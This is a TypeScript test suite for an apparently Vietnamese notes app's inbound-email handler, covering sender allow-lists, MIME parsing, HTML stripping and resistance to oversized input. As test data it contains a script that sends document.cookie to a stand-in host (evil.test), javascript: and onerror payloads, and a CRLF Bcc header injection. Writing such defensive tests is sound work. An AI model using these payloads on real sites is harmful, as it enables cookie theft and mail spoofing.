import { describe, expect, test } from "bun:test"
import { cleanText } from "../inbox/model"
import { parseEmailSenders } from "../notes/settings/capture"
import { readInboundEmail, trimMailText, verifyInboundSecret } from "./email"
import { htmlToPlainText } from "./htmlText"
import { decodeMimeWords, extractAddress, parseRawMail } from "./mime"

const ALLOWED = ["me@example.com", "partner@example.org"]
const SECRET = "s3cret-s3cret-s3cret-s3cret-0123"
const b64 = (text: string) => Buffer.from(text, "utf8").toString("base64")

describe("verifyInboundSecret", () => {
  test("accepts only the exact secret", () => {
    expect(verifyInboundSecret(SECRET, SECRET)).toBe(true)
    expect(verifyInboundSecret(`${SECRET} `, SECRET)).toBe(false)
    expect(verifyInboundSecret(SECRET.slice(0, -1), SECRET)).toBe(false)
    expect(verifyInboundSecret("", SECRET)).toBe(false)
    expect(verifyInboundSecret(null, SECRET)).toBe(false)
  })

  test("fails closed when the secret is missing or too short", () => {
    expect(verifyInboundSecret("", "")).toBe(false)
    expect(verifyInboundSecret("", undefined)).toBe(false)
    expect(verifyInboundSecret("undefined", undefined)).toBe(false)
    expect(verifyInboundSecret("short", "short")).toBe(false)
  })
})

describe("readInboundEmail", () => {
  test("a plain mail from an allowed sender", () => {
    expect(
      readInboundEmail(
        {
          from: "Me <ME@Example.com>",
          subject: "Hoá đơn tháng 12",
          text: "Tổng cộng 1.200.000đ\r\n",
        },
        ALLOWED,
      ),
    ).toEqual({
      ok: true,
      from: "me@example.com",
      subject: "Hoá đơn tháng 12",
      content: "**Hoá đơn tháng 12**\n\nTổng cộng 1.200.000đ",
    })
  })

  test("a sender that is not on the list is refused, whatever the mail says", () => {
    for (const from of [
      "stranger@example.com",
      "me@example.com.evil.test",
      "me@example.com <stranger@evil.test>",
      "",
      "not an address",
    ]) {
      const result = readInboundEmail({ from, subject: "x", text: "y" }, ALLOWED)
      expect(result.ok).toBe(false)
    }
    expect(readInboundEmail({ from: "me@example.com", text: "y" }, [])).toMatchObject({
      ok: false,
      status: 403,
    })
  })

  test("header injection in the subject is flattened to one line", () => {
    const result = readInboundEmail(
      {
        from: "me@example.com",
        subject: "Hello\r\nBcc: victim@example.com\r\n\r\n<script>alert(1)</script>\u0000",
        text: "body",
      },
      ALLOWED,
    )
    if (!result.ok) throw new Error("expected ok")
    expect(result.subject).toBe("Hello Bcc: victim@example.com <script>alert(1)</script>")
    expect(result.subject.includes("\n")).toBe(false)
    expect(result.content.split("\n")[0]).toBe(`**${result.subject}**`)
  })

  test("HTML is stripped to text; scripts, styles and tags are gone", () => {
    const result = readInboundEmail(
      {
        from: "me@example.com",
        subject: "Newsletter",
        html: `<html><head><style>p{color:red}</style></head><body>
          <script>fetch("https://evil.test/?c="+document.cookie)</script>
          <h1>Tiêu đề</h1><p>Xin chào <b>bạn</b> &amp; gia đình.</p>
          <ul><li>Một</li><li>Hai</li></ul>
          <img src="https://tracker.test/pixel.gif" onerror="alert(1)">
          <a href="javascript:alert(1)">bấm vào đây</a></body></html>`,
      },
      ALLOWED,
    )
    if (!result.ok) throw new Error("expected ok")
    expect(result.content).toContain("# Tiêu đề")
    expect(result.content).toContain("Xin chào bạn & gia đình.")
    expect(result.content).toContain("- Một")
    expect(result.content).toContain("bấm vào đây")
    for (const banned of [
      "<script",
      "fetch(",
      "<img",
      "onerror",
      "javascript:",
      "color:red",
      "<b>",
    ]) {
      expect(result.content).not.toContain(banned)
    }
  })

  test("text is preferred over HTML and is capped", () => {
    const result = readInboundEmail(
      { from: "me@example.com", text: "x".repeat(50_000), html: "<p>html</p>" },
      ALLOWED,
    )
    if (!result.ok) throw new Error("expected ok")
    expect(result.content.length).toBe(12_000)
    expect(result.content).not.toContain("html")
  })

  test("malformed bodies", () => {
    for (const payload of [null, "text", 42, [], [{ from: "me@example.com" }]]) {
      expect(readInboundEmail(payload, ALLOWED)).toMatchObject({ ok: false, status: 400 })
    }
    expect(readInboundEmail({ from: "me@example.com" }, ALLOWED)).toMatchObject({
      ok: false,
      status: 422,
    })
    expect(
      readInboundEmail({ from: "me@example.com", raw: "%%%not base64%%%" }, ALLOWED),
    ).toMatchObject({
      ok: false,
      status: 400,
    })
    expect(
      readInboundEmail(
        { from: "me@example.com", subject: { toString: () => "x" }, text: 5 },
        ALLOWED,
      ),
    ).toMatchObject({ ok: false, status: 422 })
  })

  test("a raw message: subject and body are read from it; attachments are ignored", () => {
    const raw = [
      "From: =?UTF-8?B?VsSDbiBBbmg=?= <me@example.com>",
      "To: inbox@anh.pw",
      "Subject: =?UTF-8?Q?Ghi_ch=C3=BA_t=E1=BB=AB?=",
      " =?UTF-8?Q?_email?=",
      "MIME-Version: 1.0",
      'Content-Type: multipart/mixed; boundary="outer"',
      "",
      "preamble",
      "--outer",
      'Content-Type: multipart/alternative; boundary="inner"',
      "",
      "--inner",
      "Content-Type: text/plain; charset=utf-8",
      "Content-Transfer-Encoding: quoted-printable",
      "",
      "Nh=E1=BB=9B mua s=E1=BB=AFa v=C3=A0o th=E1=BB=A9 hai=",
      " nh=C3=A9.",
      "--inner",
      "Content-Type: text/html; charset=utf-8",
      "Content-Transfer-Encoding: base64",
      "",
      b64("<p>Nhớ mua sữa</p>"),
      "--inner--",
      "--outer",
      'Content-Type: application/pdf; name="invoice.pdf"',
      'Content-Disposition: attachment; filename="invoice.pdf"',
      "Content-Transfer-Encoding: base64",
      "",
      b64("%PDF-1.7 secret"),
      "--outer--",
      "",
    ].join("\r\n")
    const parsed = parseRawMail(Buffer.from(raw, "utf8").toString("latin1"))
    expect(parsed.subject).toBe("Ghi chú từ email")
    expect(parsed.from).toBe("me@example.com")
    expect(parsed.text).toBe("Nhớ mua sữa vào thứ hai nhé.")
    expect(parsed.html).toBe("<p>Nhớ mua sữa</p>")
    expect(parsed.attachments).toBe(1)

    const result = readInboundEmail({ from: "me@example.com", raw: b64(raw) }, ALLOWED)
    expect(result).toEqual({
      ok: true,
      from: "me@example.com",
      subject: "Ghi chú từ email",
      content: "**Ghi chú từ email**\n\nNhớ mua sữa vào thứ hai nhé.",
    })
    expect(JSON.stringify(result)).not.toContain("PDF")
  })

  test("a MIME-encoded subject copied from the header is decoded", () => {
    const result = readInboundEmail(
      {
        from: "me@example.com",
        subject: "=?UTF-8?B?SG/DoSDEkcahbg==?= =?UTF-8?Q?_th=C3=A1ng_12?=",
        text: "x",
      },
      ALLOWED,
    )
    if (!result.ok) throw new Error("expected ok")
    expect(result.subject).toBe("Hoá đơn tháng 12")
  })

  test("a raw message whose visible sender is someone else is refused", () => {
    const raw = "From: Boss <boss@evil.test>\r\nSubject: Urgent\r\n\r\nPay this invoice."
    expect(readInboundEmail({ from: "me@example.com", raw: b64(raw) }, ALLOWED)).toMatchObject({
      ok: false,
      status: 403,
    })
  })
})

describe("mime helpers", () => {
  test("decodeMimeWords and extractAddress", () => {
    expect(decodeMimeWords("=?iso-8859-1?Q?Caf=E9?= =?utf-8?B?4pyT?=")).toBe("Café✓")
    expect(decodeMimeWords("plain =?bogus")).toBe("plain =?bogus")
    expect(extractAddress('"Doe, Jane" <Jane.Doe@Example.org>')).toBe("jane.doe@example.org")
    expect(extractAddress("jane@example.org")).toBe("jane@example.org")
    expect(extractAddress("nobody")).toBe("")
  })

  test("deep or endless nesting stops", () => {
    let raw = "Content-Type: text/plain\r\n\r\ncore"
    for (let i = 0; i < 20; i++) {
      raw = `Content-Type: multipart/mixed; boundary="b${i}"\r\n\r\n--b${i}\r\n${raw}\r\n--b${i}--`
    }
    expect(parseRawMail(raw).text).toBe("")
    expect(() => parseRawMail("Content-Type: multipart/mixed\r\n\r\nno boundary")).not.toThrow()
    expect(() => parseRawMail("")).not.toThrow()
  })
})

test("trimMailText drops the quoted thread and the signature", () => {
  expect(
    trimMailText("Ý chính\n\nOn Mon, 21 Dec 2026 at 09:00, A <a@b.co> wrote:\n> cũ\n> hơn"),
  ).toBe("Ý chính")
  expect(trimMailText("Nội dung\n-- \nAnh\n0900 000 000")).toBe("Nội dung")
  expect(
    trimMailText("Xem nhé\n\n---------- Forwarded message ---------\nFrom: x\n\nNội dung gốc"),
  ).toContain("Nội dung gốc")
})

test("parseEmailSenders keeps valid, distinct, lower-case addresses", () => {
  expect(
    parseEmailSenders(
      [
        " Me@Example.com ",
        "me@example.com",
        "*@example.com",
        "a@b",
        "x y@z.co",
        5,
        "Name <n@z.co>",
        "ok@sub.example.co.uk",
      ],
      [],
    ),
  ).toEqual(["me@example.com", "ok@sub.example.co.uk"])
  expect(parseEmailSenders("me@example.com", ["keep@example.com"])).toEqual(["keep@example.com"])
  expect(
    parseEmailSenders(
      Array.from({ length: 50 }, (_, i) => `a${i}@example.com`),
      [],
    ).length,
  ).toBe(20)
})

describe("hostile input is read in linear time", () => {
  const SIZE = 200 * 1024
  function timed(run: () => unknown): number {
    const started = performance.now()
    run()
    return performance.now() - started
  }

  // Before: up to 27 s for one 200 KB header.
  test("address headers", () => {
    const long = "a".repeat(SIZE)
    expect(timed(() => extractAddress(long))).toBeLessThan(500)
    expect(timed(() => extractAddress("<".repeat(SIZE)))).toBeLessThan(500)
    expect(timed(() => parseRawMail(`From: ${long}\r\nSubject: x\r\n\r\nhi`))).toBeLessThan(500)
    expect(extractAddress(`${"Long Name ".repeat(80)}<me@example.com>`)).toBe("me@example.com")
  }, 120_000)

  // Before: up to 7 s each.
  test("HTML bodies", () => {
    for (const unit of ["<!--", "<script>", "<script", "<h1>", "<h1", "<li", "<", "<a", "<body"]) {
      expect(timed(() => htmlToPlainText(unit.repeat(SIZE / unit.length)))).toBeLessThan(500)
    }
  }, 120_000)

  test("long runs of spaces in plain text", () => {
    expect(timed(() => cleanText(`x${" ".repeat(SIZE)}x`))).toBeLessThan(500)
    expect(cleanText("a  \t\nb \n\n\n\nc")).toBe("a\nb\n\nc")
  }, 120_000)

  test("a raw From header too long to read is refused, not skipped", () => {
    const raw = (from: string) => ({
      from: ALLOWED[0],
      raw: b64(`From: ${from}\r\nSubject: Hi\r\n\r\nBody`),
    })
    expect(
      readInboundEmail(raw(`${"x".repeat(2_000)} <stranger@evil.test>`), ALLOWED),
    ).toMatchObject({ ok: false, status: 403 })
    expect(readInboundEmail(raw(`Me <${ALLOWED[0]}>`), ALLOWED).ok).toBe(true)
  })

  test("HTML still becomes the same readable text", () => {
    expect(
      htmlToPlainText(
        `<html><head><title>T</title><style>p{}</style></head><body class="a"><!-- c --><h2 id=x>Tin\n mới</h2><p>Một<br/>hai &amp; ba</p><ul><li>x</li><LI class=b>y</LI></ul><table><tr><td>1</td><td>2</td></tr></table><script>if (a < b) {}</script><style>.unclosed{`,
      ),
    ).toBe("## Tin mới\n\nMột\nhai & ba\n\n- x\n- y\n\n1 2")
  })
})
